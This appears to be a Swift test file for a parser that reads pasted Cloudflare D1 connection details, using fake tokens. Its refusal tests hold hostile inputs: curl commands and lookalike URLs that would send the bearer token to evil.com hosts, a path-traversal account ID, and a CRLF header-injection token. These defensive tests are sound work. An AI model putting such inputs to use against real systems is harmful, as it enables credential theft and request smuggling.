import DBCore
import Foundation
import Testing

@Suite("Pasted connections: Cloudflare D1")
struct ConnectionPasteCloudflareTests {
    static let account = "0123456789abcdef0123456789abcdef", database = "11111111-2222-4333-8444-555555555555", other = "99999999-2222-4333-8444-555555555555"
    static let token = "cfut_FAKEfakeFAKEfakeFAKEfakeFAKEfakeFAKEfake00000000"
    static let place = ConnectionService.d1(D1Database(accountID: account, databaseID: database))

    @Test(arguments: [
        "CLOUDFLARE_ACCOUNT_ID=\(account)\nCLOUDFLARE_DATABASE_ID=\(database)\nCLOUDFLARE_D1_TOKEN=\(token)",
        "export CLOUDFLARE_API_TOKEN='\(token)'\n\n# for drizzle\nexport CLOUDFLARE_D1_DATABASE_ID=\"\(database)\"\nexport CLOUDFLARE_ACCOUNT_ID=\"\(account)\"",
        "D1_DATABASE_ID=\(database)\r\nCF_API_TOKEN=\(token)\r\nCF_ACCOUNT_ID=\(account)\r\n",
        "CLOUDFLARE_TOKEN: \(token)\nCLOUDFLARE_DATABASE_ID: \(database)\nCLOUDFLARE_ACCOUNT_ID: \(account)",
        "CLOUDFLARE_ACCOUNT_ID=\(account) CLOUDFLARE_DATABASE_ID=\(database) CLOUDFLARE_D1_TOKEN=\(token) npx drizzle-kit push",
        "DATABASE_URL=\"file:./dev.db\"\nCLOUDFLARE_ACCOUNT_ID=\(account)\nCLOUDFLARE_DATABASE_ID=\(database)\nCLOUDFLARE_D1_TOKEN=\(token) # Prisma",
        "$env:CLOUDFLARE_ACCOUNT_ID = \"\(account)\"\n$env:CLOUDFLARE_DATABASE_ID = \"\(database)\"\n$env:CLOUDFLARE_API_TOKEN = \"\(token)\"",
        "d1://\(account)/\(database)?token=\(token)",
        "cloudflare_d1://\(account):\(token)@\(database)?timeout=60",
        "cloudflare_d1+async://\(account):\(token)@\(database)",
        "curl https://api.cloudflare.com/client/v4/accounts/\(account)/d1/database/\(database)/query -H \"Authorization: Bearer \(token)\" -d '{\"sql\": \"select 1\"}'",
        "curl -X POST \\\n  -H 'Authorization: Bearer \(token)' \\\n  'https://api.cloudflare.com/client/v4/accounts/\(account)/d1/database/\(database)/raw'",
    ])
    func whole(_ text: String) throws {
        let parsed = try ConnectionStringParser.parse(text), config = parsed.config
        #expect(config.service == Self.place && config.password == Self.token)
        #expect(config.engine == .sqlite && config.hosts.isEmpty && config.username == nil && config.options.isEmpty && config.problem == nil)
        #expect(parsed.missing.isEmpty)
        #expect(!parsed.notes.joined().contains(Self.token))
    }

    @Test(arguments: [
        ("https://dash.cloudflare.com/\(account)/workers/d1/databases/\(database)", [.password]),
        ("https://api.cloudflare.com/client/v4/accounts/\(account)/d1/database/\(database)", [.password]),
        ("d1://\(account)/\(database)", [.password]),
        ("jdbc:d1://\(database)", [.accountID, .password]),
        ("jdbc:dbeaver:d1://\(database)", [.accountID, .password]),
        ("d1://any_user:\(token)@\(account)/my-database", [.databaseID]),
        ("jdbc:d1://\(account)/my-database", [.databaseID, .password]),
        ("\(token)", [.accountID, .databaseID]),
        ("CLOUDFLARE_API_TOKEN=\(token)\nCLOUDFLARE_ACCOUNT_ID=\(account)", [.databaseID]),
        ("CLOUDFLARE_ACCOUNT_ID=<your-account-id>\nCLOUDFLARE_DATABASE_ID=\(database)\nCLOUDFLARE_D1_TOKEN=<token>", [.accountID, .password]),
        ("CLOUDFLARE_ACCOUNT_ID=\(account)\nCLOUDFLARE_DATABASE_ID=my-database\nCLOUDFLARE_D1_TOKEN=\(token)", [.databaseID]),
        ("CLOUDFLARE_ACCOUNT_ID=\(account)/../../evil\nCLOUDFLARE_DATABASE_ID=\(database)", [.accountID, .password]),
    ] as [(String, Set<MissingField>)])
    func incomplete(_ text: String, _ missing: Set<MissingField>) throws {
        let parsed = try ConnectionStringParser.parse(text)
        guard case .d1(let place) = parsed.config.service else { Issue.record("not D1"); return }
        #expect(parsed.missing == missing)
        #expect(place.accountID == (missing.contains(.accountID) ? "" : Self.account))
        #expect(place.databaseID == (missing.contains(.databaseID) ? "" : Self.database))
        #expect(parsed.config.password == (missing.contains(.password) ? nil : Self.token))
        #expect(parsed.notes.count >= missing.count)
        #expect(!parsed.notes.joined().contains(Self.token))
    }

    // MARK: Wrangler

    static let json = """
    {
      // The worker
      "$schema": "node_modules/wrangler/config-schema.json",
      "name": "my-worker",
      "account_id": "\(account)",
      "d1_databases": [
        { "binding": "DB", "database_name": "my-database", "database_id": "\(database)", }, /* main */
      ],
    }
    """
    static let toml = """
    name = "my-worker" # the worker
    account_id = "\(account)"

    [[d1_databases]]
    binding = "DB"
    database_name = "my-database"
    database_id = "\(database)"
    """

    @Test(arguments: [
        json, toml, "✅ Successfully created DB 'my-database' in region WEUR\n\n\(toml)",
        "account_id = '\(account)'\nd1_databases = [\n  { binding = \"DB\", database_name = \"my-database\", database_id = \"\(database)\" }\n]",
    ])
    func wranglerFiles(_ text: String) throws {
        let parsed = try ConnectionStringParser.parse(text)
        #expect(parsed.config.service == Self.place && parsed.config.name == "my-database")
        #expect(parsed.missing == [.password] && parsed.alternatives.isEmpty)
    }

    @Test(arguments: [
        "{ \"binding\": \"DB\", \"database_name\": \"my-database\", \"database_id\": \"\(database)\" }",
        "\"d1_databases\": [\n  {\n    \"binding\": \"DB\",\n    \"database_name\": \"my-database\",\n    \"database_id\": \"\(database)\"\n  }\n],",
        "[[d1_databases]]\nbinding = \"DB\"\ndatabase_name = \"my-database\"\ndatabase_id = \"\(database)\"",
    ])
    func fragmentsOfWrangler(_ text: String) throws {
        let parsed = try ConnectionStringParser.parse(text)
        #expect(parsed.config.service == .d1(D1Database(accountID: "", databaseID: Self.database)))
        #expect(parsed.missing == [.accountID, .password] && parsed.config.problem == .missingAccount)
    }

    @Test(arguments: [
        """
        { "account_id": "\(account)", "d1_databases": [{ "database_name": "shop", "database_id": "\(database)", "preview_database_id": "local" }],
          "env": { "production": { "d1_databases": [{ "database_name": "shop", "database_id": "\(other)" }] } } }
        """,
        """
        account_id = "\(account)"
        [[d1_databases]]
        database_name = "shop"
        database_id = "\(database)"
        preview_database_id = "local"
        [env.production]
        name = "live"
        [[env.production.d1_databases]]
        database_name = "shop"
        database_id = "\(other)"
        """,
    ])
    func severalDatabases(_ text: String) throws {
        let parsed = try ConnectionStringParser.parse(text)
        #expect(parsed.config.service == Self.place)
        #expect(parsed.alternatives.map(\.service) == [.d1(D1Database(accountID: Self.account, databaseID: Self.other))])
        #expect(parsed.alternatives.map(\.environment) == [.production] && parsed.alternatives.first?.name == "shop production")
        #expect(note(parsed, contains: "2 databases"))
    }

    @Test func aTokenNextToTheFileIsUsed() throws {
        let parsed = try ConnectionStringParser.parse("\(Self.toml)\n\nCLOUDFLARE_API_TOKEN=\(Self.token)")
        #expect(parsed.config.password == Self.token && parsed.missing.isEmpty)
    }

    // MARK: Refused

    @Test(arguments: [
        "CLOUDFLARE_ACCOUNT_ID=\(account)\nCLOUDFLARE_DATABASE_ID=\(database)\nCLOUDFLARE_EMAIL=ana@acme.io\nCLOUDFLARE_API_KEY=hunter2hunter2hunter2",
        "CLOUDFLARE_ACCOUNT_ID=\(account)\nCLOUDFLARE_DATABASE_ID=\(database)\nCLOUDFLARE_API_TOKEN=0123456789abcdef0123456789abcdef01234",
        "d1://\(account)/\(database)?token=cfk_hunter2hunter2hunter2",
        "cfk_hunter2hunter2hunter2hunter2",
        "curl https://api.cloudflare.com/client/v4/accounts/\(account)/d1/database/\(database)/query -H 'X-Auth-Email: ana@acme.io' -H 'X-Auth-Key: hunter2'",
        "CLOUDFLARE_EMAIL=ana@acme.io\nCLOUDFLARE_API_KEY=hunter2hunter2hunter2",
    ])
    func globalKeysAreRefused(_ text: String) {
        let message = refusal(text)
        #expect(message.contains("Global API Key") && !message.contains("hunter2") && !message.contains("0123456789abcdef"))
    }

    @Test func aKeyNextToATokenIsNotUsed() throws {
        let config = try ConnectionStringParser.parse("CLOUDFLARE_API_KEY=hunter2\nD1_TOKEN=\(Self.token)\nD1_DATABASE_ID=\(Self.database)").config
        #expect(config.password == Self.token)
    }

    @Test func tokensOfTheBrowserAreRefused() { #expect(refusal("cfoat_hunter2hunter2hunter2").contains("login with the browser")) }

    /// Nothing that is pasted chooses the server that gets the token.
    @Test(arguments: [
        "curl https://api.evil.com/client/v4/accounts/\(account)/d1/database/\(database)/query -H 'Authorization: Bearer \(token)'",
        "http://api.cloudflare.com.evil.com/client/v4/accounts/\(account)/d1/database/\(database)",
        "https://api.cloudflare.com@evil.com/client/v4/accounts/\(account)/d1/database/\(database)",
    ])
    func otherServersAreRefused(_ text: String) {
        let message = refusal(text)
        #expect(message.contains("not an address of Cloudflare") && !message.contains(Self.token))
    }

    @Test func aTokenThatWouldBreakItsHeaderIsRefused() {
        #expect(refusal("d1://\(Self.account)/\(Self.database)?token=abc%0d%0aX-Evil:%201").contains("characters"))
    }

    /// The same variables are there to publish the Worker.
    @Test func anotherDatabaseInTheSameFileWins() throws {
        let parsed = try ConnectionStringParser.parse("CLOUDFLARE_ACCOUNT_ID=\(Self.account)\nCLOUDFLARE_API_TOKEN=\(Self.token)\nDATABASE_URL=postgres://ana:pw@db.acme.io/shop")
        #expect(parsed.config.engine == .postgres && parsed.config.password == "pw")
    }
}
